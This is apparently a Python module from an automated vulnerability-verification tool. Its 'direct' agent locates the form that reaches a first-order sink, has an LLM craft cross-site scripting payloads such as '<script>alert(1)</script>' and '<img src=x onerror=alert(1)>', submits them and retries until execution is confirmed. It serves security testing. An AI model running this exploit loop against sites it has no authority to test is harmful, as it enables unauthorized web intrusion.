"""Direct (first-order) agent.

First-order slices name both the input parameter and the sink on one request
path, so the pipeline is the trigger agent's skeleton minus the database: prove
the entry, deliver a payload through the application's own form, and let
``verify_tag`` decide. Delivery, candidate ranking, payload shapes, length
budgeting and the verdict vocabulary are the same pieces the inject and trigger
agents use — this module only sequences them.

Family selection is by slice origin (the navi ``direct/`` tree), never by
inspecting slice features.
"""

from __future__ import annotations

import json
import os
import secrets
import string
from typing import Any
from urllib.parse import urlencode

from tia.ad.llm import LlmClient
from tia.cap.delivery import DeliveryAttempt
from tia.cap.domscan import parse
from tia.cap.entry import (
    EntryPlan,
    derive_payload_constraints,
    infer_entry,
)
from tia.cap.forms import (
    PageForm,
    find_form,
    forms_from_document,
    forms_from_formparse,
    merge_forms,
)
from tia.cap.investigate import prior_facts, run_investigation
from tia.cap.navigation import accept_location
from tia.cap.tags import TAG_SLOT, attach_tag, roll_tag
from tia.dom.trigger import _POST_VAR_RE, StageRecord, TriggerResult, normalize_slice
from tia.inf.accounts import public_catalog
from tia.inf.reports import write_case_report
from tia.inf.runtime import get_runtime
from tia.inf.settings import attempt_limit
from tia.orch.kernel import Kernel, LocalToolClient, ToolCallError, ToolClient
from tia.orch.learning import record_case
from tia.sinks.base import Observation, trigger_verdict
from tia.sinks.registry import sink_class_for


def _attempts() -> int:
    return attempt_limit("direct", 8)


def _tag() -> str:
    alphabet = string.ascii_lowercase + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(4))


async def run_direct(
    raw_slice: dict[str, Any],
    *,
    base_url: str,
    payload_base: str = "<script>alert(1)</script>",
    budget: int = 40,
    client: ToolClient | None = None,
    slice_id: str | None = None,
    feedback: str = "",
    shape_hint: str = "",
) -> TriggerResult:
    """D0–D6: case, entry, candidates, delivery, verification, report."""
    del payload_base  # shapes come from the observed context, not a template
    raw = normalize_slice(raw_slice)
    kernel = Kernel(
        "inject",  # same capability surface as the trigger/inject agents
        case_id=None,
        budget=budget,
        client=client or LocalToolClient("inject"),
    )
    source_param = _source_param(raw)
    opened = await kernel.call(
        "case_open",
        {"slice": raw, "agent": "direct", "write_targets": []},
    )
    case_id = str(opened["case_id"])
    kernel.case_id = case_id
    kernel.slice_id = slice_id
    stages = [StageRecord("D0", True, f"case={case_id}")]
    notes: dict[str, Any] = {"order_mode": "direct", "source_param": source_param}

    file, line, sink_code = _sink_of(raw)
    if not file:
        stages.append(StageRecord("D1", False, "slice has no sink file"))
        return await _finish(kernel, case_id, "NOT_EXECUTED", stages, notes)

    # D1 Source context: the parameter, its method and the sink shape.
    window = await kernel.call("source_read", {"file": file, "around": {"line": line, "n": 40}})
    text = "\n".join(str(item.get("text", "")) for item in window.get("lines", []))
    plan = infer_entry(text)
    post_params = sorted(set(_POST_VAR_RE.findall(text)))
    if source_param and source_param not in post_params:
        post_params.append(source_param)
    notes.update(
        {
            "sink_file": file,
            "sink": f"{file}:{line}",
            "sink_code": sink_code,
            "source_window_sha256": window.get("sha256"),
            "entry_plan": {"method": plan.method, "has_filter": plan.has_filter},
            "params": post_params,
        }
    )
    stages.append(StageRecord("D1", True, f"file={file}:{line} method={plan.method} params={post_params}"))

    # D2 Entry: the model locates the page and the parameter that reaches the sink.
    entry = await _stage_d2_entry(
        kernel,
        base_url=base_url,
        file=file,
        line=line,
        sink_code=sink_code,
        text=text,
        params=post_params,
        notes=notes,
        stages=stages,
    )
    if entry is None:
        return await _finish(
            kernel, case_id, str(notes.get("d2_verdict") or "READ_NOT_REFLECTED"), stages, notes
        )
    form = entry["form"]
    param = entry["param"]
    body = entry["body"]
    notes["entry"] = entry["entry"]
    stages.append(
        StageRecord("D2", True, f"action={form.action} method={form.method} param={param}")
    )

    # D3 Length budget through the same ``budget_solve`` tool used elsewhere.
    field = _field_for(form, param)
    maxlength = field.maxlength if field is not None else None
    limits = await kernel.call(
        "budget_solve",
        {"maxlength": maxlength} if maxlength else {"validation_limit": 4096},
    )
    allowed = int(limits.get("max_payload_len") or 0)
    notes["budget"] = {
        "maxlength": maxlength,
        "allowed": allowed,
        "limiting_factor": limits.get("limiting_factor"),
    }
    notes["page_excerpt"] = body[:1500]
    stages.append(StageRecord("D3", True, f"maxlength={maxlength} allowed={allowed}"))

    # D4 payload by the model, then the local form submission and verification.
    crafted = await _stage_d3_payload(
        kernel,
        file=file,
        line=line,
        sink_code=sink_code,
        text=text,
        form=form,
        param=param,
        allowed=allowed,
        feedback=feedback,
        shape_hint=shape_hint,
        notes=notes,
        stages=stages,
    )
    if crafted is None:
        return await _finish(kernel, case_id, "ENV_ERROR", stages, notes)
    payload, field_name = crafted

    async def _send(
        method: str,
        values: dict[str, str],
        files: dict[str, dict[str, str]],
        account: str = "",
        url: str = "",
        headers: dict[str, str] | None = None,
    ) -> dict[str, Any]:
        target = url or form.action
        request: dict[str, Any] = {"method": method, "url": target}
        if account:
            request["account_label"] = account
        extra = dict(headers or {})
        if method.upper() == "POST":
            request["body"] = urlencode(values)
            extra.setdefault("Content-Type", form.enctype)
            request["headers"] = extra
        else:
            request["params"] = values
            if extra:
                request["headers"] = extra
        if files:
            request["files"] = files
        result = await kernel.call("http_request", request)
        return {
            "status": result.get("status"),
            "body": str(result.get("body") or ""),
            "content_type": str(result.get("content_type") or "text/html"),
            "probe_hit": False,
        }

    async def _accept(attempt: DeliveryAttempt, page: dict[str, Any]) -> bool:
        used_tag = attempt.tag or ""
        verify = await kernel.call(
            "verify_tag",
            {
                "html": attempt.html,
                "content_type": attempt.content_type or "text/html",
                "tag": used_tag,
                "payload": attempt.payload,
            },
        )
        attempt.extra = {"verify": verify, "shape": _shape_of(attempt.payload, used_tag)}
        best = verify.get("best") if isinstance(verify.get("best"), dict) else {}
        return bool(verify.get("found") and best.get("executable"))

    attempts: list[dict[str, Any]] = []
    last_feedback = ""
    recrafts = 0
    for step_index in range(max(1, _attempts())):
        attempt_tag = roll_tag()
        tagged_payload = attach_tag(payload, attempt_tag)
        values = {item.name: item.value for item in form.fields}
        values[field_name or param] = tagged_payload
        page = await _send(
            form.method.upper(), values, {}, entry.get("account", ""), form.action, None
        )
        attempt = DeliveryAttempt(
            round=len(attempts),
            method=form.method.upper(),
            url=form.action,
            values=values,
            payload=tagged_payload,
            plan_source="investigation",
            account=str(entry.get("account") or ""),
            tag=attempt_tag,
            status=page.get("status"),
            content_type=str(page.get("content_type") or "text/html"),
            html=str(page.get("body") or ""),
        )
        ok = await _accept(attempt, page)
        verify = (attempt.extra or {}).get("verify") or {}
        best_verify = verify.get("best")
        best: dict[str, Any] = best_verify if isinstance(best_verify, dict) else {}
        attempts.append(
            {
                "shape": (attempt.extra or {}).get("shape"),
                "payload": attempt.payload,
                "delivered": page.get("status") is not None,
                "status": attempt.status,
                "found": bool(verify.get("found")),
                "executable": bool(best.get("executable")),
                "context_kind": best.get("context_kind"),
                "reason": best.get("executable_reason"),
                "html": attempt.html,
                "tag": attempt_tag,
                "verify": verify,
            }
        )
        if ok:
            break
        last_feedback = (
            f"attempt {len(attempts)} rendered the tag as {best.get('context_kind') or 'unknown'}; "
            f"executable={bool(best.get('executable'))}; reason={best.get('executable_reason') or 'none'}. "
            f"markup around the tag: {(best.get('chain_html') or '')[:600]}"
        )
        if recrafts >= 2 or step_index + 1 >= _attempts():
            break
        recrafts += 1  # noqa: SIM113 - one recraft per failed attempt, not the loop index
        again = await _stage_d3_payload(
            kernel,
            file=file,
            line=line,
            sink_code=sink_code,
            text=text,
            form=form,
            param=param,
            allowed=allowed,
            feedback=last_feedback,
            shape_hint=str(best.get("context_kind") or ""),
            notes=notes,
            stages=stages,
            rebuild=True,
        )
        if again is None:
            break
        payload, field_name = again

    notes["attempts"] = attempts
    stages.append(StageRecord("D4", True, f"attempts={len(attempts)}"))

    sink_class = sink_class_for(str(raw.get("kind") or "Xss"))
    outcome = sink_class.accept(
        Observation(channel="attempts", marker_seen=any(a.get("found") for a in attempts),
                    facts={"attempts": attempts}),
        context="",
    )
    verdict = trigger_verdict(outcome)
    explanation = outcome.reason
    notes["explanation"] = explanation
    chosen = next((item for item in attempts if item.get("executable")), None) or next(
        (item for item in attempts if item.get("found")), None
    )
    if chosen is not None:
        notes["payload"] = chosen.get("payload")
        notes["payload_constraints"] = {
            **derive_payload_constraints(
                chosen.get("verify") or {},
                column=param,
                column_length=maxlength,
                payload=str(chosen.get("payload") or ""),
            ),
            "field": param,
            "maxlength": maxlength,
        }
    return await _finish(kernel, case_id, verdict, stages, notes)


_HINT = (
    "use the form fields the page shows and any extra field the source expects; "
    "put an HTML/JavaScript (XSS) payload containing the tag in the parameter that "
    "reaches the sink; never a SQL statement"
)


def _shape_of(payload: str, tag: str) -> str:
    lowered = payload.lower()
    if "onerror" in lowered:
        return "img_onerror"
    if "<script" in lowered:
        return "script_tag"
    if "on" in lowered and "=" in lowered:
        return "attr_event"
    if payload == tag:
        return "tag"
    return "custom"


async def _deliver_and_verify(
    kernel: Kernel,
    form: PageForm,
    param: str,
    payload: str,
    candidate: Any,
    tag: str,
    shape: str = "tag",
) -> dict[str, Any]:
    """Fill the form, submit it, and classify the response with ``verify_tag``."""
    values = {item.name: item.value for item in form.fields}
    for key, value in (getattr(candidate, "values", None) or {}).items():
        if key in values:
            values[key] = str(value)
    if param:
        values[param] = payload
    try:
        if form.method == "post":
            response = await kernel.call(
                "http_request",
                {
                    "method": "POST",
                    "url": form.action,
                    "body": urlencode(values),
                    "headers": {"Content-Type": form.enctype},
                },
            )
        else:
            response = await kernel.call(
                "http_request",
                {"method": "GET", "url": form.action, "params": values},
            )
    except ToolCallError as exc:
        body = exc.envelope.error
        return {
            "shape": shape,
            "payload": payload,
            "candidate": getattr(candidate, "basis", None),
            "delivered": False,
            "error": body.code if body else "TOOL_ERROR",
        }
    html = str(response.get("body", ""))
    verify = await kernel.call(
        "verify_tag",
        {
            "html": html,
            "tag": tag,
            "payload": payload,
            "content_type": str(response.get("content_type") or "text/html"),
        },
    )
    best = verify.get("best") if isinstance(verify.get("best"), dict) else {}
    execution = None
    if bool(best.get("executable")):
        try:
            confirmed = await kernel.call(
                "verify_tag",
                {
                    "url": form.action,
                    "tag": tag,
                    "payload": payload,
                    "execute": True,
                    "execute_method": form.method.upper(),
                    "execute_fields": values,
                },
            )
            execution = confirmed.get("execution")
        except ToolCallError:
            execution = None
    return {
        "shape": shape,
        "payload": payload,
        "candidate": getattr(candidate, "basis", None),
        "delivered": True,
        "status": response.get("status"),
        "found": bool(verify.get("found")),
        "occurrences": verify.get("occurrence_count", 0),
        "executable": bool(best.get("executable")),
        "context_kind": best.get("context_kind"),
        "reason": best.get("executable_reason"),
        "node_path": best.get("node_path"),
        "execution": execution,
        "verify": verify,
    }


def _source_param(raw: dict[str, Any]) -> str:
    sources = raw.get("sources")
    if isinstance(sources, list) and sources and isinstance(sources[0], dict):
        return str(sources[0].get("param") or "")
    return ""


def _pick_param(plan: EntryPlan, params: list[str], forms: list[PageForm]) -> str:
    names = {name for form in forms for name in form.names}
    for param in params:
        if param in names:
            return param
    for field in plan.fields:
        if field.name in names:
            return field.name
    return params[0] if params else (plan.fields[0].name if plan.fields else "")


def _field_for(form: PageForm, param: str) -> Any:
    return next((item for item in form.fields if item.name == param), None)


async def _finish(
    kernel: Kernel,
    case_id: str,
    verdict: str,
    stages: list[StageRecord],
    notes: dict[str, Any],
) -> TriggerResult:
    store = get_runtime().store
    store.set_case_verdict(case_id, verdict, ceiling="EXECUTABLE")
    record_case(store, {"sinkFile": str(notes.get("sink_file") or "")}, verdict, notes)
    notes["account"] = os.environ.get("TIA_ACCOUNT") or "anonymous (no login)"
    store.merge_case_notes(case_id, notes)
    report = await kernel.report()
    store.set_case_report(case_id, report)
    write_case_report(store, case_id)
    stages.append(StageRecord("D6", True, "report generated"))
    return TriggerResult(
        case_id=case_id,
        verdict=verdict,
        residue=0,
        report=report,
        stages=stages,
        notes=notes,
        trace=kernel.trace,
    )


def _sink_of(raw: dict[str, Any]) -> tuple[str, int, str]:
    sink = raw.get("sink")
    if isinstance(sink, dict):
        return str(sink.get("file") or ""), int(sink.get("line") or 0), str(sink.get("code") or "")
    if isinstance(sink, str) and ":" in sink:
        head, _, rest = sink.partition(":")
        line_text, _, code = rest.partition(" ")
        return head, int(line_text) if line_text.isdigit() else 0, code
    return str(raw.get("sinkFile") or ""), int(raw.get("sinkLine") or 0), str(raw.get("sinkCode") or "")


async def _stage_d2_entry(
    kernel: Kernel,
    *,
    base_url: str,
    file: str,
    line: int,
    sink_code: str,
    text: str,
    params: list[str],
    notes: dict[str, Any],
    stages: list[StageRecord],
) -> dict[str, Any] | None:
    """D2: the model names the page and the parameter that reach the sink."""
    model = LlmClient.from_env()
    if model is None:
        notes["d2_verdict"] = "ENV_ERROR"
        stages.append(StageRecord("D2", False, "no model configured for D2"))
        return None
    accounts = public_catalog(get_runtime().settings.accounts_path)
    accepted: list[Any] = []

    def validate(reply: dict[str, Any]) -> tuple[bool, str]:
        location = accept_location(reply, base_url=base_url, accounts=accounts)
        if location is None:
            return False, (
                "url must be an absolute same-origin http(s) page, method GET or POST, "
                "params an object with at most 8 scalar values and no probe tag"
            )
        accepted.append(location)
        return True, ""

    await run_investigation(
        model,
        kernel.call,
        agent="direct",
        stage="D2 page and entry",
        task=(
            "Locate the page that prints this sink and name the request parameters that "
            "make it print. Read the sink, the code that includes it and the page's forms; "
            "answer with the page url, the method, the parameters it needs and the account."
        ),
        context=chr(10).join(
            [
                f"site root: {base_url}",
                f"sink: {file}:{line}",
                f"sink code: {sink_code}",
                f"params named by the slice: {', '.join(params) or '(none)'}",
                f"accounts: {json.dumps(accounts, ensure_ascii=False)}",
                "source around the sink:",
                text[:4000],
            ]
        ),
        tools=[
            "source_read",
            "source_grep",
            "endpoint_search",
            "includer_trace",
            "form_parse",
            "flow_lookup",
            "http_request",
            "trace_run",
        ],
        submit_schema=(
            '{"url": "http://host/path.php", "method": "GET|POST", '
            '"params": {"<name>": "<value>"}, "account": "<label or empty>", '
            '"why": "<what in the source shows this page reaches the sink>"}'
        ),
        validate=validate,
        notes=notes,
        prior=prior_facts(notes),
    )
    if not accepted:
        notes["d2_verdict"] = "READ_NOT_REFLECTED"
        stages.append(StageRecord("D2", False, "the model did not name a page"))
        return None
    location = accepted[-1]
    request: dict[str, Any] = {"method": "GET", "url": location.url}
    if location.params:
        request["params"] = location.params
    if location.account:
        request["account_label"] = location.account
    page = await kernel.call("http_request", request)
    status = int(page.get("status") or 0)
    notes["page_status"] = status
    if status >= 400:
        notes["d2_verdict"] = "READ_NOT_REFLECTED"
        stages.append(StageRecord("D2", False, f"page status {status}"))
        return None
    body = str(page.get("body") or "")
    parsed = await kernel.call(
        "form_parse", {"html": body, "base_url": location.url, "max_forms": 20}
    )
    doc_forms = forms_from_document(parse(body), location.url)
    forms = merge_forms(
        doc_forms, forms_from_formparse(parsed.get("forms") or [], location.url)
    )
    names = {name for form in forms for name in form.names}
    located_params = [str(key) for key in (location.params or {})]
    param = next((name for name in located_params if name in names), "")
    if not param:
        param = _pick_param(infer_entry(text), params, forms)
    form = find_form(forms, param)
    if form is None and forms:
        form = forms[0]
    if form is None:
        notes["d2_verdict"] = "NOT_EXECUTED"
        stages.append(StageRecord("D2", False, "no form on the entry page"))
        return None
    notes["entry_location"] = location.to_dict()
    return {
        "form": form,
        "param": param,
        "body": body,
        "account": location.account,
        "entry": {
            "url": form.action,
            "method": form.method,
            "param": param,
            "fields": form.names,
            "page_url": location.url,
            "params": dict(location.params or {}),
            "account": location.account,
            "csrf_candidates": list(
                (parsed.get("forms") or [{}])[0].get("csrf_candidates") or []
            ),
        },
    }


async def _stage_d3_payload(
    kernel: Kernel,
    *,
    file: str,
    line: int,
    sink_code: str,
    text: str,
    form: PageForm,
    param: str,
    allowed: int,
    feedback: str,
    shape_hint: str,
    notes: dict[str, Any],
    stages: list[StageRecord],
    rebuild: bool = False,
) -> tuple[str, str] | None:
    """D3: the model crafts the payload that should execute in this sink."""
    model = LlmClient.from_env()
    if model is None:
        stages.append(StageRecord("D3", False, "no model configured for D3"))
        return None
    fields = {item.name: item.value for item in form.fields}
    accepted: list[tuple[str, str]] = []

    def validate(reply: dict[str, Any]) -> tuple[bool, str]:
        payload = str(reply.get("payload") or "")
        field = str(reply.get("field") or param)
        if TAG_SLOT not in payload:
            return False, f"payload must contain the marker {TAG_SLOT}"
        bare = payload.replace(TAG_SLOT, "").strip()
        if not bare or not any(ch in bare for ch in "<&\"'"):
            return False, (
                "the marker alone is not a payload: put the markup that should execute "
                f"around {TAG_SLOT}"
            )
        if allowed and len(payload) > allowed:
            return False, f"payload is {len(payload)} characters; the field allows {allowed}"
        if field and fields and field not in fields:
            return False, f"field must be one of {sorted(fields)}"
        accepted.append((payload, field))
        return True, ""

    context_parts = [
        f"sink: {file}:{line}",
        f"sink code: {sink_code}",
        f"form: {form.action} ({form.method})",
        f"form fields: {json.dumps(fields, ensure_ascii=False)}",
        f"payload field: {param}",
        f"max payload length: {allowed or '(unknown)'} characters",
        "source around the sink:",
        text[:4000],
    ]
    if shape_hint:
        context_parts.append(f"the previous read rendered the tag in this context: {shape_hint}")
    if feedback:
        context_parts.append(f"feedback from the last attempt: {feedback}")
    await run_investigation(
        model,
        kernel.call,
        agent="direct",
        stage="D3 rebuild payload" if rebuild else "D3 payload",
        task=(
            "Craft the payload that should execute when this page prints the sink. Put the "
            f"marker {TAG_SLOT} inside it; local code replaces the marker with one fresh tag "
            "per attempt. Match the real context the sink prints into and the field length; "
            "for an HTML text sink that means markup such as <script>alert(1)</script> or "
            "<img src=x onerror=alert(1)>. Never send the marker alone."
        ),
        context=chr(10).join(context_parts),
        tools=[
            "source_read",
            "source_grep",
            "context_classify",
            "filter_analyze",
            "http_request",
            "trace_run",
        ],
        submit_schema=(
            '{"payload": "<value to submit, containing ' + TAG_SLOT + '>", '
            '"field": "<form field name>", "why": "<what in the sink proves it executes>"}'
        ),
        validate=validate,
        notes=notes,
        prior=prior_facts(notes),
    )
    if not accepted:
        stages.append(StageRecord("D3", False, "no payload was crafted"))
        return None
    notes["payload_from_model"] = True
    return accepted[-1]
